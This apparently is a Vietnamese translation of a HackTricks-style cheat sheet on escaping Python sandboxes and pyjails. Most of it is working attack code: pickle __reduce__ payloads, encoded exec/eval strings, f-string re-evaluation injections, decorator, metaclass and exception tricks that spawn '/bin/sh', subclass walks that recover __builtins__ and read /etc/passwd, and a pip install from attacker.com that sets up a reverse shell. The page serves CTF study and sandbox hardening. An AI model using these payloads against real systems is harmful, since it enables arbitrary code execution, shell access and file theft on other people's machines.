# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Vượt qua sandbox Python

{{#include ../../../banners/hacktricks-training.md}}

Đây là một số thủ thuật để vượt qua các biện pháp bảo vệ sandbox Python và thực thi lệnh tùy ý.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>Thư viện thực thi lệnh

Điều đầu tiên bạn cần biết là liệu mình có thể thực thi mã trực tiếp bằng một thư viện đã được nhập sẵn hay có thể nhập bất kỳ thư viện nào sau đây:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Hãy nhớ rằng các hàm _**open**_ và _**read**_ có thể hữu ích để **đọc tệp** bên trong sandbox Python và **viết một đoạn mã** mà bạn có thể **thực thi** để **vượt qua** sandbox.

> [!CAUTION] > Hàm **Python2 input()** cho phép thực thi mã Python trước khi chương trình gặp sự cố.

Python cố gắng **tải thư viện từ thư mục hiện tại trước** (lệnh sau sẽ in ra nơi Python đang tải các mô-đun): `python3 -c 'import sys; print(sys.path)'`

![Vượt qua sandbox Python - Thư viện thực thi lệnh: Python cố gắng tải thư viện từ thư mục hiện tại trước (lệnh sau sẽ in ra nơi Python đang tải các mô-đun...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>Vượt qua sandbox pickle bằng các gói Python được cài đặt mặc định

### <span class="translation-source-anchor" id="default-packages"></span>Các gói mặc định

Bạn có thể tìm thấy **danh sách các gói được cài đặt sẵn** tại đây: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Lưu ý rằng thông qua pickle, bạn có thể khiến môi trường Python **nhập các thư viện tùy ý** đã được cài đặt trên hệ thống.\
Ví dụ, pickle sau đây sẽ nhập thư viện pip khi được tải để sử dụng thư viện này:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

Để biết thêm thông tin về cách pickle hoạt động, hãy xem: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Gói Pip

Thủ thuật được chia sẻ bởi **@isHaacK**

Nếu bạn có quyền truy cập vào `pip` hoặc `pip.main()`, bạn có thể cài đặt một gói tùy ý và tạo shell ngược bằng cách gọi:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Bạn có thể tải gói để tạo shell ngược tại đây. Lưu ý rằng trước khi sử dụng, bạn nên **giải nén gói, thay đổi `setup.py` và điền IP của mình để tạo shell ngược**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Gói này có tên là `Reverse`. Tuy nhiên, gói được tạo đặc biệt để khi bạn thoát khỏi shell ngược, phần còn lại của quá trình cài đặt sẽ thất bại, vì vậy **sẽ không có gói Python nào được cài thêm trên máy chủ** khi bạn thoát.

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Thăm dò khả năng đánh giá biểu thức Python

Khi đầu vào có vẻ được đánh giá như một biểu thức Python, một lệnh gọi vô hại đến `str()` có thể giúp xác nhận rằng kết quả đang được thực thi chứ không phải được phản hồi nguyên văn. Điều chỉnh dấu ngoặc kép xung quanh cho phù hợp với ngữ cảnh chèn mã:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Đừng coi riêng phép thăm dò này là bằng chứng cho thấy có thể chạy các câu lệnh tùy ý hoặc lệnh hệ điều hành; điểm tiếp nhận có thể chỉ cho phép một ngôn ngữ biểu thức bị giới hạn.

Các điểm truy cập web liên quan: [chèn mẫu phía máy chủ](../../../pentesting-web/ssti-server-side-template-injection/README.md) và [giải tuần tự hóa](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Đánh giá mã Python

> [!WARNING]
> Lưu ý rằng exec cho phép chuỗi nhiều dòng và dấu ";", nhưng eval thì không (hãy kiểm tra toán tử walrus)

Nếu một số ký tự bị cấm, bạn có thể dùng biểu diễn **hex/octal/B64** để **vượt qua** hạn chế:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>Các điểm tiếp nhận việc đánh giá lại f-string

Một lỗi khác nhưng rất phổ biến là **chèn dữ liệu do kẻ tấn công kiểm soát vào chuỗi rồi đánh giá chuỗi đó dưới dạng f-string**. Đây **không phải** Jinja/SSTI; chính trình thông dịch Python thực thi mọi thứ được đặt bên trong `{...}` ở bước đánh giá thứ hai:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Vì vậy, nếu dấu ngoặc nhọn, dấu nháy, dấu chấm, dấu gạch dưới và dấu ngoặc đơn được cho phép, một payload như sau thường cho phép thực thi lệnh:

```python
{__import__("os").popen("id").read()}
```

Nếu khoảng trắng hoặc ký tự đặc biệt của shell bị lọc, hãy bọc lệnh bằng Base64 rồi giải mã bên trong biểu thức:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

Các mẫu hữu ích để tìm kiếm:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Mã tạo template bằng dữ liệu người dùng rồi gọi `eval`, `exec` hoặc `compile` trên chuỗi đã được dựng lại
- Trình xử lý XML/JSON xác thực ký tự bằng regex nhưng vẫn cho phép `{}` và dấu nháy

Nếu điểm tiếp nhận nằm sau một endpoint Flask phân tích XML/byte thô từ `request.data`, hãy nhớ rằng `curl -d` mặc định dùng `application/x-www-form-urlencoded`, khiến `request.data` có thể trống. Thay vào đó, hãy dùng kiểu nội dung **không phải biểu mẫu** :

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Các thư viện khác cho phép đánh giá mã Python

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

Xem thêm một trường hợp thoát khỏi bộ đánh giá bị sandbox hóa trong thực tế ở các trình tạo PDF:

- Đánh giá biểu thức ba dấu ngoặc nhọn [[[...]]] của ReportLab/xhtml2pdf → RCE (CVE-2023-33733). Kỹ thuật này lợi dụng rl_safe_eval để truy cập function.__globals__ và os.system từ các thuộc tính được đánh giá (ví dụ: màu phông chữ), đồng thời trả về một giá trị hợp lệ để quá trình kết xuất không bị gián đoạn.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>Toán tử và các mẹo ngắn

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>So khớp mẫu cấu trúc như một cách đọc thuộc tính ngầm

Trong Python 3.10 trở lên, mẫu lớp trước tiên kiểm tra `isinstance(subject, Class)`. Với mẫu vị trí, Python ánh xạ các vị trí thông qua `Class.__match_args__` rồi đọc nội bộ các thuộc tính đó từ subject.<sup>[[18]](#references)</sup>

Bộ lọc AST chỉ từ chối các thao tác đọc `ast.Attribute` hoặc lời gọi `getattr()` có thể bỏ sót đường đi qua `ast.MatchClass` này. Cách này yêu cầu cho phép `match/case` và có một lớp tương thích mà `__match_args__` có thể thay đổi; đây không phải cách vượt qua hạn chế nếu đối tượng được kiểm tra được bọc trong proxy thực thi cùng hạn chế đó.<sup>[[17]](#references)</sup>

Ví dụ, `namedtuple()` có thể tạo ra một lớp khả biến ngay cả khi các hàm dựng sẵn được cung cấp không có `__build_class__`. Nếu các chuỗi dunder nguyên dạng bị lọc, hãy tạo tên đó trong lúc chạy. Mẫu bên dưới truy xuất `__reduce_ex__` mà không đọc nó thông qua cú pháp thuộc tính được gửi lên; trong sandbox được báo cáo, giao thức 4 trả về hàm Python thực `copyreg.__newobj__` làm phần tử đầu tiên của cấu trúc tái tạo.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

Mẫu lớp thứ hai cần khớp với hàm thực đó trước khi có thể đọc `__globals__`. Phương thức thay thế `_safe_type()` được báo cáo đã trả về một **proxy kiểu hàm có thể thay đổi** cho `type(lambda: None)`, nhưng proxy này vẫn vượt qua bước kiểm tra thực thể hàm. Chỉ khi có hành vi proxy không an toàn đó thì phần tiếp theo mới có thể làm lộ từ điển `__builtins__` ban đầu cùng mục `__import__` của nó; kiểu hàm bất biến thực sự không thể bị sửa đổi theo cách này. Xem [khôi phục builtins](#builtins) để biết các nguyên hàm nhập mô-đun và thực thi lệnh tiếp theo.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>Vượt qua các biện pháp bảo vệ bằng mã hóa (UTF-7)

Trong [**bài viết này**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy), UFT-7 được dùng để tải và thực thi mã python tùy ý bên trong một môi trường có vẻ như là sandbox:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

Cũng có thể vượt qua cơ chế này bằng các kiểu mã hóa khác, chẳng hạn như `raw_unicode_escape` và `unicode_escape`.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>Thực thi Python không cần gọi hàm

Nếu bạn đang ở trong một nhà tù python **không cho phép bạn gọi hàm**, vẫn có một số cách để **thực thi các hàm và mã tùy ý** , cũng như **các lệnh**.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>RCE bằng [decorator](https://docs.python.org/3/glossary.html#term-decorator)

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>RCE bằng cách tạo đối tượng và nạp chồng

Nếu bạn có thể **khai báo một lớp** và **tạo một đối tượng** của lớp đó, bạn có thể **viết/ghi đè các phương thức khác nhau** để chúng được **kích hoạt** **mà không cần** **gọi trực tiếp**.

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>RCE bằng lớp tùy chỉnh

Bạn có thể sửa đổi một số **phương thức lớp** (_bằng cách ghi đè các phương thức lớp hiện có hoặc tạo lớp mới_) để chúng **thực thi mã tùy ý** khi được **kích hoạt** mà không cần gọi trực tiếp.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>Tạo đối tượng bằng [siêu lớp](https://docs.python.org/3/reference/datamodel.html#metaclasses)

Điểm mấu chốt là siêu lớp cho phép chúng ta **tạo một thực thể của lớp mà không cần gọi trực tiếp hàm khởi tạo** , bằng cách tạo một lớp mới với lớp đích làm siêu lớp.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>Tạo đối tượng bằng ngoại lệ

Khi một **ngoại lệ được kích hoạt** , một đối tượng **Exception** sẽ được **tạo ra** mà bạn không cần gọi trực tiếp hàm khởi tạo (một thủ thuật từ [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>Các cách RCE khác

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>Đọc tệp bằng help và license trong builtins

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>Các hàm dựng sẵn

- [**Các hàm builtins của python2**](https://docs.python.org/2/library/functions.html)
- [**Các hàm builtins của python3**](https://docs.python.org/3/library/functions.html)

Nếu bạn có thể truy cập đối tượng **`__builtins__`** , bạn có thể nhập thư viện (lưu ý rằng ở đây bạn cũng có thể dùng cách biểu diễn chuỗi khác được trình bày trong phần trước):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Không có Builtins

Khi không có `__builtins__`, bạn sẽ không thể nhập bất cứ thứ gì, thậm chí cũng không thể đọc hay ghi tệp vì **tất cả các hàm toàn cục** (như `open`, `import`, `print`...) **chưa được tải**.\
Tuy nhiên, **theo mặc định, Python nhập rất nhiều mô-đun vào bộ nhớ**. Những mô-đun này có vẻ vô hại, nhưng một số trong đó **cũng nhập các chức năng nguy hiểm** mà ta có thể truy cập để thậm chí **thực thi mã tùy ý**.<sup>[[4]](#references)[[5]](#references)</sup>

Trong các ví dụ sau, bạn có thể thấy cách **lạm dụng** một số mô-đun “**vô hại**” đã được tải để **truy cập** các **chức năng** **nguy hiểm** bên trong chúng.

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Bên dưới là một hàm lớn hơn**](#recursive-search-of-builtins-globals) để tìm hàng chục/**hàng trăm** **vị trí** có thể tìm thấy **builtins**.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python2 và Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Payload Builtins

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>Globals và locals

Kiểm tra **`globals`** và **`locals`** là một cách hay để biết bạn có thể truy cập những gì.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Bên dưới là một hàm lớn hơn**](#recursive-search-of-builtins-globals) để tìm hàng chục/**hàng trăm** **vị trí** có thể tìm thấy **globals**.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>Khám phá khả năng thực thi tùy ý

Ở đây tôi muốn giải thích cách dễ dàng phát hiện **thêm các chức năng nguy hiểm đã được tải** và đề xuất các cách khai thác đáng tin cậy hơn.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>Truy cập các lớp con bằng cách vượt qua biện pháp bảo vệ

Một trong những phần nhạy cảm nhất của kỹ thuật này là có thể **truy cập các lớp con của lớp cơ sở**. Trong các ví dụ trước, việc này được thực hiện bằng `''.__class__.__base__.__subclasses__()`, nhưng còn **những cách khả thi khác**:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
